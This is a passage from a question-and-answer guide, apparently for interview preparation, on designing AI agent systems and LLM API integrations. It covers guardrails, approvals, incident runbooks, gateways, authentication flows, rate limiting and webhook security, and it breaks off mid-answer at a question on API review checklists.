> - Cache retrieval results for repeated queries within a session.
> - Never cache write actions.

**Q449.** How do you architect an agent framework choice — build vs. adopt? Name your criteria.

<!-- answer -->
> **Answer:** Criteria:
>
> - Does it meet our needs (tools, memory, multi-agent, streaming)?
> - Maturity and community/support.
> - Observability and testing support.
> - Security and control.
> - Lock-in risk and flexibility.
> - Our team's skills.
>
> Usually **adopt** a proven framework (or a managed service) and build only missing parts.

**Q450.** Design a migration from a chatbot to an agentic system without breaking existing users.

<!-- answer -->
> **Answer:**
>
> - Keep the chatbot working as is.
> - Add agent features behind it for specific tasks (one at a time).
> - Release to a small group first; compare results.
> - Keep the same UI so users barely notice.
> - Expand as quality is proven.

**Q451.** How would you introduce agents into a process governed by SOX controls?

<!-- answer -->
> **Answer:**
>
> - Map which SOX controls apply to the process.
> - Agents prepare work; humans approve key steps (separation of duties).
> - Full audit trails of agent actions.
> - Change management for prompts and models.
> - Test and document controls; auditors review.

**Q452.** Design guardrails that prevent an agent from taking irreversible actions.

<!-- answer -->
> **Answer:**
>
> - Mark irreversible actions in the tool registry.
> - Require human approval for them.
> - Prefer reversible alternatives (archive instead of delete).
> - Dry-run first; backups before changes.
> - Hard blocks for the most dangerous actions.

**Q453.** How do you evaluate tool-call correctness separately from reasoning correctness?

<!-- answer -->
> **Answer:**
>
> - **Tool-call correctness:** compare the tool name and arguments with expected ones (exact checks).
> - **Reasoning correctness:** check if the plan and conclusions make sense (LLM judge or human).
> - Score them separately in the eval.

**Q454.** Design an approach for agents to operate on stale or eventually-consistent data.

<!-- answer -->
> **Answer:**
>
> - Show data freshness (timestamps).
> - Re-check critical data right before acting.
> - Use version checks to avoid overwriting newer changes.
> - Allow the agent to wait or retry if data is not yet consistent.

**Q455.** How do you architect an agent that must explain its plan before executing it?

<!-- answer -->
> **Answer:**
>
> - The agent first creates a plan (structured list of steps).
> - The plan is shown to the user (or checked automatically).
> - After approval, the agent executes.
> - If the plan changes, it explains again.

### 5.3 Advanced / Scenario (Q456–Q490)

**Q456.** `[ANTH]` Design a multi-agent system for enterprise financial close with full auditability.

<!-- answer -->
> **Answer:**
>
> - **Agents:** data collector (pulls ledgers), reconciliation agent (matches accounts), variance analyst (explains differences), reporting agent (drafts statements).
> - **Orchestrator** in a durable workflow following the close calendar.
> - Humans approve journal entries and final reports.
> - Every action logged with evidence and links.
> - Calculations done with code, not the LLM.

**Q457.** `[AWS]` Design an agent architecture on AWS with Step Functions, Lambda, and Bedrock Agents.

<!-- answer -->
> **Answer:**
>
> - **Step Functions** runs the overall workflow (durable steps, retries, waits for approval).
> - **Bedrock Agents** handle reasoning and tool selection.
> - **Lambda** functions act as tools (action groups) that call APIs.
> - DynamoDB for state, CloudWatch/X-Ray for monitoring, IAM for permissions.

**Q458.** `[MSFT]` Design an agent that spans Microsoft 365, Dynamics, and a legacy ERP.

<!-- answer -->
> **Answer:**
>
> - Microsoft Graph for M365 data (email, calendar, files).
> - Dynamics APIs for CRM/ERP data.
> - An adapter service for the legacy ERP (wrapping old interfaces).
> - Agent hosted in Azure; SSO with Entra ID; acts as the user.
> - Tools for each system; approvals for writes.

**Q459.** `[SFDC]` Design an agentic solution over Salesforce with Apex, Flow, and external API actions.

<!-- answer -->
> **Answer:**
>
> - Use Salesforce's agent features (Agentforce) or an external agent connected via APIs.
> - **Apex** and **Flow** as actions (safe, tested business logic).
> - External API actions via Named Credentials.
> - Respect user permissions and sharing rules.
> - Approvals for risky changes; audit logs.

**Q460.** `[GOOG]` Design an agent system serving consumers at 50,000 QPS with strict safety requirements.

<!-- answer -->
> **Answer:**
>
> - Mostly use fast, cheap models; cache heavily.
> - Very strong safety filters on inputs and outputs.
> - Limited, safe tools only (no risky actions for consumers).
> - Global, autoscaled infrastructure.
> - Rate limits and abuse protection.

**Q461.** `[OAI]` A customer's agent works in demos and fails in production. Diagnose systematically.

<!-- answer -->
> **Answer:**
>
> 1. Compare demo inputs with real inputs (messier, longer, different).
> 2. Check tool failures and timeouts in production.
> 3. Check rate limits and latency.
> 4. Check permissions and real data access.
> 5. Look at traces of failed runs.
> 6. Build an eval set from real failures and fix them.

**Q462.** An agent deleted production records it shouldn't have. Conduct the post-incident architecture review.

<!-- answer -->
> **Answer:**
>
> - Timeline: what happened, step by step (from traces and logs).
> - Why it could happen: too-broad permissions, no approval, unclear tool, injection, or a bug.
> - Fixes: least privilege, approvals for deletes, soft-delete, dry runs, limits, better tool design.
> - Restore the records from backups; notify owners.

**Q463.** Your agent's task completion rate is 62%. Design the improvement program.

<!-- answer -->
> **Answer:**
>
> - Analyze failures by category (wrong tool, missing data, tool errors, bad planning).
> - Fix the biggest category first.
> - Improve tools and descriptions, add missing tools.
> - Better prompts and examples.
> - Track the completion rate weekly.

**Q464.** Design an agent system where the cost per task must stay under $0.40.

<!-- answer -->
> **Answer:**
>
> - Use cheaper models for most steps; strong models only when needed.
> - Limit steps and tool calls.
> - Prompt caching and shorter contexts.
> - Cache tool results.
> - Monitor cost per task and stop runs over budget.

**Q465.** An agent takes 14 minutes for a task users expect in 2. Redesign.

<!-- answer -->
> **Answer:**
>
> - Find the slow parts with tracing.
> - Run steps in parallel.
> - Use faster models for simple steps; lower effort.
> - Give better tools so fewer steps are needed.
> - Cache data.
> - Show progress, and return early results.

**Q466.** Design a multi-agent architecture where agents are owned by different vendors.

<!-- answer -->
> **Answer:**
>
> - Agents connect through a standard protocol and contracts.
> - Strong authentication between vendors.
> - Validate all messages; treat them as untrusted.
> - Clear SLAs and data agreements.
> - Your orchestrator controls the flow and logs everything.

**Q467.** Design the trust and verification model when one agent consumes another's output.

<!-- answer -->
> **Answer:**
>
> - Validate the input against a schema.
> - Check claims with sources or rules.
> - Use confidence scores.
> - Escalate unclear or high-risk outputs to a human.
> - Never let one agent's text act as instructions to another.

**Q468.** A customer wants full autonomy; risk wants full approval. Design the middle ground.

<!-- answer -->
> **Answer:**
>
> - Use risk tiers: low-risk actions autonomous, medium need light approval, high always need approval.
> - Start with more approvals; reduce them as the agent proves reliable.
> - Monitoring and audits for autonomous actions.
> - Agree with both sides on the rules.

**Q469.** Design an agent that negotiates with an external party's agent. What controls do you add?

<!-- answer -->
> **Answer:**
>
> - Set limits: price ranges, terms the agent can accept.
> - Anything outside limits needs human approval.
> - Treat the other agent's messages as untrusted.
> - Log the full negotiation.
> - A human approves the final agreement.

**Q470.** Your agents make redundant tool calls, tripling cost. Diagnose and fix.

<!-- answer -->
> **Answer:**
>
> - Look at traces to find repeated calls (same tool, same arguments).
> - Causes: agent forgets results, poor context, unclear tool outputs.
> - Fixes: cache results, keep results in context, better tool outputs, limits on repeated calls.

**Q471.** Design an architecture where agent capabilities are gated by user entitlement.

<!-- answer -->
> **Answer:**
>
> - Each user's entitlements decide which tools are loaded for their agent.
> - Check entitlements again at each tool call.
> - Premium features enabled by license.

**Q472.** Design an evaluation suite of 200 agent trajectories: how do you build and maintain it?

<!-- answer -->
> **Answer:**
>
> - Collect real tasks and expected outcomes; write trajectories for key cases.
> - Cover common tasks, edge cases, errors, and safety tests.
> - Grade on final outcome, required and forbidden steps, and efficiency.
> - Update when tools or requirements change; add new production failures.

**Q473.** Design an agent system that handles 6 concurrent tenants with strict isolation.

<!-- answer -->
> **Answer:**
>
> - Separate data stores or strict tenant filters.
> - Separate credentials per tenant.
> - Per-tenant quotas and queues.
> - Tenant ID in every request and log.
> - Tests that try cross-tenant access.

**Q474.** Design the incident response runbook for an agent behaving anomalously in production.

<!-- answer -->
> **Answer:**
>
> 1. Detect the alert (cost, errors, odd actions).
> 2. Pause the agent (kill switch).
> 3. Assess the impact from logs.
> 4. Undo harmful actions.
> 5. Find the root cause.
> 6. Fix, test, and resume carefully.
> 7. Postmortem.

**Q475.** Design a canary deployment strategy for agent prompt and tool changes.

<!-- answer -->
> **Answer:**
>
> - Release changes to a small share of runs (for example 5%).
> - Compare success rate, cost, errors, and safety metrics with the old version.
> - Expand if good; roll back automatically if worse.

**Q476.** Design an agent that must comply with a "no autonomous customer contact" policy.

<!-- answer -->
> **Answer:**
>
> - Remove direct send tools from the agent.
> - The agent only drafts messages.
> - A human must review and send.
> - Technical blocks so no code path can contact customers automatically.

**Q477.** Design an approach to detect an agent stuck in a reasoning loop, in real time.

<!-- answer -->
> **Answer:**
>
> - Watch for repeated similar actions or thoughts.
> - Watch for no progress after several steps.
> - Count steps and cost in real time.
> - When detected, stop the loop and try a different approach or escalate.

**Q478.** Design an agent architecture for a warehouse operations system with physical-world consequences.

<!-- answer -->
> **Answer:**
>
> - The agent only suggests or plans; physical actions go through safe control systems with safety checks.
> - Human approval for anything risky.
> - Hard safety limits in the control systems (not in the AI).
> - Simulation before real changes.
> - Emergency stop.

**Q479.** A tool's API changes without notice and agents fail silently. Design the detection layer.

<!-- answer -->
> **Answer:**
>
> - Validate tool responses against expected schemas.
> - Alert when errors or empty results increase.
> - Daily contract tests against the API.
> - Monitor tool success rates.

**Q480.** Design a contract-testing approach between agents and the tools they call.

<!-- answer -->
> **Answer:**
>
> - Each tool has a contract: input schema and expected output schema.
> - Tests check that tools match their contracts.
> - Agents' tool usage is tested against the contracts.
> - Run in CI when tools or agents change.

**Q481.** Design the architecture for agent skills that non-engineers can author safely.

<!-- answer -->
> **Answer:**
>
> - Skills are written as text instructions plus approved building blocks (no free code).
> - Templates and a simple editor.
> - Automated checks (security, format) and tests.
> - Review before publishing.
> - Version control and owners.

**Q482.** Design an approach for agents that must work with an unreliable legacy mainframe interface.

<!-- answer -->
> **Answer:**
>
> - Wrap the mainframe in an adapter service with retries, timeouts, and queues.
> - Make calls idempotent.
> - Cache read data.
> - Handle slow responses with async patterns.
> - Fall back to humans when it fails.

**Q483.** Design a system where agent decisions must be reviewable by a compliance officer weeks later.

<!-- answer -->
> **Answer:**
>
> - Log each decision with inputs, data used, reasoning summary, and outcome.
> - Store with model and prompt versions.
> - Provide a search and review UI.
> - Keep records as long as required.

**Q484.** Design agent orchestration when three specialist agents disagree.

<!-- answer -->
> **Answer:**
>
> - Ask each specialist for its answer with evidence and confidence.
> - A judge agent or rules pick based on evidence quality.
> - If unclear or high-risk, escalate to a human.
> - Log the disagreement.

**Q485.** Design an agent architecture that supports both synchronous chat and asynchronous background work.

<!-- answer -->
> **Answer:**
>
> - One shared agent runtime.
> - **Sync:** chat requests run directly with streaming.
> - **Async:** background jobs go into a queue with durable workflows.
> - Users get notified when background work finishes.
> - Shared tools, memory, and logs.

**Q486.** Present the ROI case for replacing an RPA estate with agents. What are the risks you name upfront?

<!-- answer -->
> **Answer:** **ROI:** RPA bots break when screens change and need lots of maintenance. Agents handle variation and unstructured inputs, so fewer exceptions and less maintenance. Show savings: maintenance hours, exception handling, and faster processing.
>
> **Risks to name upfront:** less predictable behavior, model costs, security and injection risks, need for evaluation and monitoring, and a migration effort. Suggest keeping RPA for stable, simple processes.

**Q487.** Design an agent system that degrades to a deterministic workflow when confidence is low.

<!-- answer -->
> **Answer:**
>
> - The agent reports a confidence score.
> - When confidence is low (or checks fail), switch to a fixed workflow (rules, forms, human queue).
> - Log when this happens and review.

**Q488.** Design the security architecture for agents with database write access.

<!-- answer -->
> **Answer:**
>
> - Use a separate DB user with only needed permissions (no DROP/DELETE unless needed).
> - Use stored procedures or APIs instead of raw SQL.
> - Validate all queries and limit affected rows.
> - Approvals for large changes.
> - Backups, audit logs, and monitoring.

**Q489.** Whiteboard a complete enterprise agent platform: runtime, tools, memory, evaluation, governance, observability.

<!-- answer -->
> **Answer:**
>
> - **Runtime:** agent orchestration with durable workflows, sandboxes, and model gateway.
> - **Tools:** MCP servers, tool registry, permissions.
> - **Memory:** session and long-term memory stores.
> - **Evaluation:** trajectory tests, production sampling.
> - **Governance:** policies, approvals, risk tiers, audit logs.
> - **Observability:** traces, metrics, cost tracking, alerts.

**Q490.** Design the 12-month roadmap from a single agent pilot to an enterprise agent platform.

<!-- answer -->
> **Answer:**
>
> - **Months 1–3:** improve the pilot; add evaluation and monitoring; define governance.
> - **Months 4–6:** build the shared platform (runtime, tool registry, gateway); launch 2–3 more agents.
> - **Months 7–9:** self-service onboarding for teams; MCP integrations; memory.
> - **Months 10–12:** scale to many teams, autonomy tiers, cost optimization, and full governance.

---

[↑ Back to contents](#contents)

<a id="section-6"></a>

## Section 6 — APIs & Integration (Q491–Q570)

### 6.1 Foundational (Q491–Q515)

**Q491.** Describe the anatomy of an LLM API request and response.

<!-- answer -->
> **Answer:** **Request:** the endpoint and auth header (API key or token), plus a JSON body with the model name, messages (system and user/assistant turns), optional tools, maximum output length, and options (streaming, output format).
>
> **Response:** an ID, the model used, the content (text and/or tool calls), a stop reason (finished, length limit, tool call), and usage (input and output token counts, used for billing).

**Q492.** What is the difference between synchronous, streaming, and batch inference APIs?

<!-- answer -->
> **Answer:**
>
> - **Synchronous:** send a request, wait, get the full answer. Simple; good for short tasks.
> - **Streaming:** the answer arrives in small pieces as it is generated. Good for chat (feels faster).
> - **Batch:** send many requests together; results come back later (minutes to hours) at lower cost. Good for offline work.

**Q493.** Explain server-sent events and why LLM APIs use them.

<!-- answer -->
> **Answer:** **Server-sent events (SSE)** keep one HTTP connection open and the server sends a series of small messages ("events") as they are ready.
>
> LLM APIs use it because answers are generated token by token — SSE lets users see text right away instead of waiting for the full answer. It is simple and works over normal HTTP.

**Q494.** What HTTP status codes should an LLM client handle explicitly?

<!-- answer -->
> **Answer:**
>
> - **400:** bad request — fix the request; don't retry.
> - **401/403:** auth problems — check keys/permissions; don't retry.
> - **404:** wrong model or endpoint.
> - **408/timeouts:** retry with backoff.
> - **413:** request too large — shorten it.
> - **429:** rate limited — wait (respect `retry-after`) and retry.
> - **500/502/503:** server errors — retry with backoff.
> - **529 (or similar):** provider overloaded — retry or fail over.

**Q495.** Explain exponential backoff with jitter and why jitter matters.

<!-- answer -->
> **Answer:** **Exponential backoff:** wait longer after each failure (1s, 2s, 4s, 8s…).
>
> **Jitter:** add a random amount to each wait.
>
> Jitter matters because without it, many clients that failed at the same moment retry at the same moment again, causing another overload spike. Randomness spreads retries out.

**Q496.** What is idempotency and how do you implement it for a non-deterministic API?

<!-- answer -->
> **Answer:** Idempotency means doing the same request twice has the same effect as once.
>
> For AI APIs: the client sends a unique **idempotency key** with the request. The server saves the result for that key. If the same key arrives again (a retry), the server returns the **saved result** instead of calling the model again — so no duplicate actions and the same answer, even though the model itself is non-deterministic.

**Q497.** Define rate limiting by requests, tokens, and concurrency.

<!-- answer -->
> **Answer:**
>
> - **Requests per minute:** how many calls you can make.
> - **Tokens per minute:** how much text (input and/or output) you can process.
> - **Concurrency:** how many requests can run at the same time.
>
> LLM providers usually limit all three; whichever runs out first stops you.

**Q498.** What is a token bucket vs. a leaky bucket algorithm?

<!-- answer -->
> **Answer:**
>
> - **Token bucket:** a bucket fills with "tokens" at a steady rate; each request uses tokens. Allows **bursts** up to the bucket size.
> - **Leaky bucket:** requests enter a queue and leave at a **fixed rate**. Smooths traffic, no bursts.
>
> Token bucket is more common for API limits.

**Q499.** Explain the difference between a hard rate limit and a soft quota.

<!-- answer -->
> **Answer:**
>
> - **Hard rate limit:** requests above the limit are **rejected** right away (for example 429).
> - **Soft quota:** a target or budget; going over triggers **warnings**, slowdowns, or review, but requests may still go through for a while.
>
> Use hard limits to protect systems and soft quotas to manage budgets.

**Q500.** What is API versioning and how should an AI platform handle it?

<!-- answer -->
> **Answer:** API versioning lets you change an API without breaking existing users (for example `/v1/` vs `/v2/`, or a version header).
>
> An AI platform should: version its own APIs, pin **model versions** too (behavior changes even without API changes), announce deprecations with dates, and run old and new versions side by side during migration.

**Q501.** Define a webhook and when you'd use one instead of polling.

<!-- answer -->
> **Answer:** A **webhook** is a URL you give to another system; it **calls you** when something happens (for example "batch finished").
>
> Use webhooks instead of polling when events are rare or unpredictable — polling wastes requests and adds delay.

**Q502.** Explain OAuth 2.0 authorization code flow vs. client credentials flow.

<!-- answer -->
> **Answer:**
>
> - **Authorization code flow:** for apps acting **on behalf of a user**. The user logs in and consents; the app gets a code and exchanges it for tokens. (Use PKCE for public apps.)
> - **Client credentials flow:** for **machine-to-machine** calls with no user. The app uses its own ID and secret to get a token.

**Q503.** What is a service account and when is it the wrong choice?

<!-- answer -->
> **Answer:** A service account is an identity for a program, not a person.
>
> It's the **wrong choice** when the action should respect a specific **user's permissions** — for example an assistant reading documents. A service account with broad access could show users data they shouldn't see. Use delegated user tokens instead.

**Q504.** Define token exchange and on-behalf-of flows.

<!-- answer -->
> **Answer:** **Token exchange / on-behalf-of (OBO):** a service receives a user's token and exchanges it for a new token to call another service **as that same user**, often with narrower scopes.
>
> This keeps the user's identity and permissions across a chain of services.

**Q505.** What is mTLS and when would you require it?

<!-- answer -->
> **Answer:** **mTLS (mutual TLS):** both the client and the server show certificates and verify each other, not just the server.
>
> Require it for service-to-service traffic inside sensitive systems (zero-trust networks), for partner integrations, and for high-security APIs.

**Q506.** Explain the difference between an API key, a bearer token, and a signed request.

<!-- answer -->
> **Answer:**
>
> - **API key:** a long secret string identifying the caller. Simple, but long-lived and easy to leak.
> - **Bearer token:** a (usually short-lived) token, like an OAuth access token; whoever holds it can use it.
> - **Signed request:** each request is signed with a secret key (for example AWS SigV4), proving the sender and that the request wasn't changed. More secure; the secret is never sent.

**Q507.** What is a circuit breaker and what states does it have?

<!-- answer -->
> **Answer:** A **circuit breaker** stops calling a failing service for a while to prevent wasted calls and cascading failures.
>
> States:
>
> - **Closed:** normal; calls go through.
> - **Open:** too many failures; calls fail fast without trying.
> - **Half-open:** after a pause, a few test calls are allowed; if they succeed, close; if not, open again.

**Q508.** Define bulkhead isolation.

<!-- answer -->
> **Answer:** **Bulkhead isolation** separates resources (thread pools, connections, queues) for different dependencies or customers, like watertight compartments on a ship. If one dependency becomes slow, it only uses up its own compartment, and the rest of the system keeps working.

**Q509.** What is a dead letter queue and where does it fit in an AI pipeline?

<!-- answer -->
> **Answer:** A **dead letter queue (DLQ)** stores messages that failed processing after several retries, so they don't block the queue or get lost.
>
> In an AI pipeline: documents that fail parsing or embedding, or requests that keep failing, go to the DLQ for investigation and reprocessing.

**Q510.** Explain the difference between at-least-once and exactly-once delivery.

<!-- answer -->
> **Answer:**
>
> - **At-least-once:** every message is delivered, but maybe more than once (duplicates possible). Common and simpler.
> - **Exactly-once:** each message has its effect only once. Hard to achieve; usually done with at-least-once delivery plus idempotent processing.

**Q511.** What is backpressure and how do you signal it to callers?

<!-- answer -->
> **Answer:** **Backpressure** means telling callers to slow down when the system is overloaded.
>
> Signal it with: `429 Too Many Requests` or `503` with a `Retry-After` header, queue-full errors, or slowing down acceptance of new work — so callers wait instead of piling on.

**Q512.** Define an API contract and how you'd test it.

<!-- answer -->
> **Answer:** An **API contract** is the agreed definition of an API: endpoints, request and response formats, errors, and behavior (often an OpenAPI spec).
>
> Test it with **contract tests**: automated checks that the provider returns what the contract says and that consumers work with it (for example with tools like Pact or schema validation in CI).

**Q513.** What is GraphQL's relevance, if any, to AI APIs?

<!-- answer -->
> **Answer:** GraphQL lets clients request exactly the fields they need in one query.
>
> For AI: it can be a flexible data source for agents (fetch exactly what's needed), but letting an LLM write GraphQL freely is risky (huge or slow queries). Usually wrap it in fixed tools with limits. It is not common for the model APIs themselves.

**Q514.** Explain gRPC vs. REST for inference services.

<!-- answer -->
> **Answer:**
>
> - **gRPC:** binary, fast, strongly typed, supports streaming both ways. Good for internal service-to-service inference calls with high throughput.
> - **REST (HTTP/JSON):** simple, widely supported, easy to debug. Good for public and cross-team APIs.
>
> Many systems use gRPC internally and REST at the edge.

**Q515.** What is an OpenAPI spec's role in tool definition for agents?

<!-- answer -->
> **Answer:** An OpenAPI spec describes REST endpoints and their parameters. It can be used to **automatically generate tool definitions** (names, inputs) for agents.
>
> But it usually needs manual work: choosing which endpoints to expose, writing better "when to use" descriptions, and setting risk levels.

### 6.2 Intermediate & Scenario (Q516–Q570)

**Q516.** Design an AI gateway: what are its responsibilities?

<!-- answer -->
> **Answer:** Responsibilities:
>
> - Authentication and identity of callers.
> - Routing to models/providers, with failover.
> - Rate limits, quotas, and budgets.
> - Logging, tracing, and cost tracking.
> - Security: PII redaction, content filters, policy checks.
> - Caching.
> - Streaming support.
> - A single, stable API for all apps.

**Q517.** How do you implement per-tenant token quotas in a gateway?

<!-- answer -->
> **Answer:**
>
> - Identify the tenant from the API key or token.
> - Keep counters (for example in Redis) of tokens used per tenant per minute and per month.
> - Before each request, estimate tokens; reject or queue if over the quota.
> - After the response, update with actual tokens used.
> - Alerts at thresholds and dashboards per tenant.

**Q518.** Design a request routing layer that considers model health, cost, and latency.

<!-- answer -->
> **Answer:**
>
> - Keep live data on each model: health (error rates), latency, and cost.
> - Rules decide: allowed models for this request (policy) → among healthy ones, pick by priority (cheapest that meets quality and latency needs).
> - Circuit breakers remove unhealthy models.
> - Log the routing decision.

**Q519.** How do you handle streaming responses through a gateway without losing observability?

<!-- answer -->
> **Answer:**
>
> - Pass the stream through chunk by chunk (no buffering).
> - Count tokens as they pass (or read final usage events).
> - Record timing: time to first token and total time.
> - Write the log entry when the stream ends (including partial results if cancelled).
> - Attach the trace ID to everything.

**Q520.** Design a retry strategy for streaming requests that fail mid-stream.

<!-- answer -->
> **Answer:**
>
> - If the failure happens **before any output** reaches the user, retry silently.
> - If it happens **mid-stream**, either restart and tell the UI to clear and redraw, or ask the model to continue from the partial text.
> - Limit retries and show an error with a retry button if they fail.
> - Use idempotency keys for any actions.

**Q521.** How do you architect timeouts across a chain of five services ending in an LLM call?

<!-- answer -->
> **Answer:**
>
> - Set one **overall deadline** at the start (for example 10 seconds).
> - Pass the remaining time to each service (deadline propagation).
> - Each service's timeout is shorter than its caller's.
> - Retry at only one layer to avoid multiplying retries.
> - Give the LLM call most of the budget.

**Q522.** Design an approach for handling long-running inference behind a synchronous HTTP API.

<!-- answer -->
> **Answer:**
>
> - Accept the request and return **202 Accepted** with a job ID immediately.
> - Run the inference in the background (queue + worker).
> - The client polls a status endpoint or gets a webhook when done.
> - Or use streaming to keep the connection active and show progress.

**Q523.** How do you expose an AI capability as an internal API that 40 teams can consume?

<!-- answer -->
> **Answer:**
>
> - A versioned internal API (REST or SDK) with clear docs.
> - Self-service API keys per team.
> - Per-team quotas and usage dashboards.
> - Examples, templates, and support channels.
> - Stable contracts, SLAs, and deprecation policies.

**Q524.** Design the SDK you'd give internal teams. What does it hide and what does it expose?

<!-- answer -->
> **Answer:** **Hide:** auth details, retries and backoff, provider differences, logging/tracing setup, and PII handling.
>
> **Expose:** simple functions (chat, stream, embed, structured output), model choice by logical names, prompt versions, metadata tags (team, feature), and access to raw options when needed.

**Q525.** How do you handle API contract changes when consumers are agents, not humans?

<!-- answer -->
> **Answer:**
>
> - Agents are sensitive to changes in tool names, descriptions, and response formats.
> - Version the tools; don't change existing ones in breaking ways.
> - Add new versions alongside old ones.
> - Run agent eval tests against new versions before switching.
> - Monitor agent success rates after changes.

**Q526.** Design an approach to convert 300 existing REST endpoints into agent-usable tools.

<!-- answer -->
> **Answer:**
>
> - Do not expose all 300. Analyze which endpoints users really need.
> - Group them into task-level tools (maybe 20–40).
> - Generate a first draft from OpenAPI specs; then improve names and descriptions by hand.
> - Add risk levels, permissions, and approvals for write tools.
> - Test tool selection with an agent eval set.

**Q527.** How would you decide which endpoints become MCP tools and which stay REST-only?

<!-- answer -->
> **Answer:**
>
> - **MCP tools:** endpoints that support common user tasks agents need (search, read, simple safe actions).
> - **REST only:** admin operations, bulk/system operations, risky or rarely used endpoints, and very complex ones.
>
> Start small and add more as real needs appear.

**Q528.** Design an integration between an LLM application and an event-driven architecture.

<!-- answer -->
> **Answer:**
>
> - AI processing services **subscribe** to events (for example "ticket created").
> - They process the event (call the LLM) and **publish** new events with results ("ticket classified").
> - Use queues for buffering, retries, and dead-letter handling.
> - Make processing idempotent.

**Q529.** How do you handle ordering guarantees when AI processing is asynchronous?

<!-- answer -->
> **Answer:**
>
> - Partition events by an entity key (for example ticket ID) so events for the same entity are processed in order.
> - Include version numbers or timestamps and ignore older updates.
> - Process one event at a time per entity if strict order is needed.

**Q530.** Design an approach for AI-driven writes into a system of record with optimistic locking.

<!-- answer -->
> **Answer:**
>
> - Read the record with its **version number** (or ETag).
> - The AI proposes changes.
> - Write back with "update only if version still = X."
> - If the version changed (someone else edited it), reload, re-check, and retry or ask a human.

**Q531.** How do you architect an integration when the source system rate-limits you at 10 requests/second?

<!-- answer -->
> **Answer:**
>
> - Put calls behind a rate limiter (10/s) with a queue.
> - Batch requests if the API supports it.
> - Cache results.
> - Use change events or delta queries instead of full scans.
> - Prioritize important requests.

**Q532.** Design a bulk data synchronization pattern between a SaaS system and a vector store.

<!-- answer -->
> **Answer:**
>
> - First load: bulk export or paginated bulk API.
> - Ongoing: incremental sync with change events or "modified since" queries.
> - Store IDs, versions, and timestamps to detect changes.
> - Handle deletes.
> - Regular reconciliation to catch missed changes.

**Q533.** How do you handle schema drift in an upstream API that your agent depends on?

<!-- answer -->
> **Answer:**
>
> - Validate responses against expected schemas; alert on new or missing fields.
> - Use an adapter layer that maps the API to your internal model — fix changes in one place.
> - Contract tests run daily.
> - Make code tolerant of extra fields.

**Q534.** Design an anti-corruption layer between an AI platform and a legacy ERP.

<!-- answer -->
> **Answer:** An **anti-corruption layer** is a translation service between your clean AI platform and the messy legacy ERP.
>
> - It converts ERP formats and codes into clear business objects.
> - Hides old protocols and quirks.
> - Handles retries and errors.
>
> The AI platform only talks to this layer, never directly to the ERP.

**Q535.** How would you architect an integration where the legacy system only supports flat-file exchange?

<!-- answer -->
> **Answer:**
>
> - Create files in the required format on a schedule (for example nightly CSV).
> - Transfer via SFTP with encryption.
> - Read response files and process them.
> - Track each file with IDs, checksums, and status.
> - Alert on missing or failed files.

**Q536.** Design a webhook receiver that handles bursts of 100,000 events triggered by an AI action.

<!-- answer -->
> **Answer:**
>
> - The receiver only validates and quickly writes each event to a queue/stream, then returns 200.
> - Workers process from the queue at a safe pace.
> - Autoscale receivers and workers.
> - Deduplicate by event ID.
> - Use rate limits and backpressure.

**Q537.** How do you secure webhooks from spoofing?

<!-- answer -->
> **Answer:**
>
> - Verify a **signature** (HMAC with a shared secret) on every webhook.
> - Check timestamps to block replays.
> - Use HTTPS only.
> - Allowlist sender IPs if possible.
> - Reject unsigned or old requests.

**Q538.** Design a callback architecture for asynchronous batch inference completion.

<!-- answer -->
> **Answer:**
>
> - When submitting the batch, save the job ID and a callback URL (or poll).
> - When the provider finishes, receive the webhook (or detect completion by polling).
> - A worker downloads results, matches them by ID, and processes them.
> - Notify the next system or user.

**Q539.** How do you handle partial success in a bulk API call to a model provider?

<!-- answer -->
> **Answer:**
>
> - Results include per-item status.
> - Save successful items.
> - Retry failed items (only those) in a new batch.
> - Send permanent failures to a review queue.

**Q540.** Design an approach for API cost attribution down to the end user.

<!-- answer -->
> **Answer:**
>
> - Every request carries end-user ID, tenant, and feature (validated by the gateway).
> - Calculate cost per request from token usage and prices.
> - Store cost records in a data warehouse.
> - Aggregate by user, tenant, and feature.

**Q541.** How do you architect multi-region API routing for data residency compliance?

<!-- answer -->
> **Answer:**
>
> - Store each user's data region.
> - The routing layer sends requests only to endpoints in allowed regions.
> - If no allowed region is available, fail rather than send elsewhere.
> - Logs also stay in the region.

**Q542.** Design an approach for API-level canary releases of a new model version.

<!-- answer -->
> **Answer:**
>
> - The gateway sends a small share of traffic (for example 5%) to the new model version.
> - Sticky by user.
> - Compare quality, errors, latency, and cost.
> - Increase gradually or roll back automatically.

**Q543.** How do you handle a provider's breaking API change with 100 downstream consumers?

<!-- answer -->
> **Answer:**
>
> - Your gateway or adapter absorbs the change: update the adapter once.
> - Keep your own API the same for the 100 consumers.
> - Test with consumer contract tests.
> - If your API must change, version it and give consumers time to migrate.

**Q544.** Design the error taxonomy your AI API returns. What do consumers need to distinguish?

<!-- answer -->
> **Answer:** Consumers need to tell apart:
>
> - **Client errors** (bad input, not allowed) — don't retry.
> - **Rate limits/quota** — retry later.
> - **Temporary server/provider errors** — retry.
> - **Timeouts.**
> - **Safety/policy blocks** — show a message; don't retry.
> - **Content/validation problems** (output didn't meet schema).
>
> Each error has a code, message, and whether it is retryable.

**Q545.** How do you architect graceful degradation when a dependency's latency spikes 10x?

<!-- answer -->
> **Answer:**
>
> - Use timeouts so slow calls fail quickly.
> - Circuit breakers to stop calling the slow dependency.
> - Fallbacks: cached data, defaults, or partial answers.
> - Bulkheads so the slow dependency doesn't block other work.
> - Show users a reduced experience.

**Q546.** Design a request coalescing strategy for identical concurrent queries.

<!-- answer -->
> **Answer:** Request coalescing: when many identical requests arrive at once, send **one** request to the model and share the result with all waiting callers.
>
> - Use a key (hash of the request).
> - The first request runs; others wait for its result.
> - Then store the result in cache.

**Q547.** How do you handle authentication for an agent that acts as multiple different users?

<!-- answer -->
> **Answer:**
>
> - For each task, use the token of the **user the task is for** (delegated OAuth tokens), not one shared identity.
> - Store tokens securely per user.
> - Every action is logged with the user and agent IDs.
> - Never mix tokens between users.

**Q548.** Design an approach to propagate user identity through a chain: UI → gateway → agent → tool → system of record.

<!-- answer -->
> **Answer:**
>
> - The UI gets the user's token (SSO).
> - The gateway validates it and passes a signed identity token on.
> - The agent receives the identity and passes it with each tool call.
> - Tools use token exchange (OBO) to call the system of record **as the user**.
> - Each step logs the user ID.

**Q549.** How do you prevent the confused-deputy problem in an AI integration layer?

<!-- answer -->
> **Answer:** Confused deputy: a powerful service is tricked into using its power for someone who shouldn't have it.
>
> Prevent it:
>
> - Act with the **user's** permissions, not a powerful service account.
> - Check authorization on every request.
> - Do not let content (documents, emails) trigger actions without checks.
> - Require approval for risky actions.

**Q550.** Design an API design review checklist specifically for AI-consumed APIs.

<!-- answer -->
> **Answer:** Checklist:
>
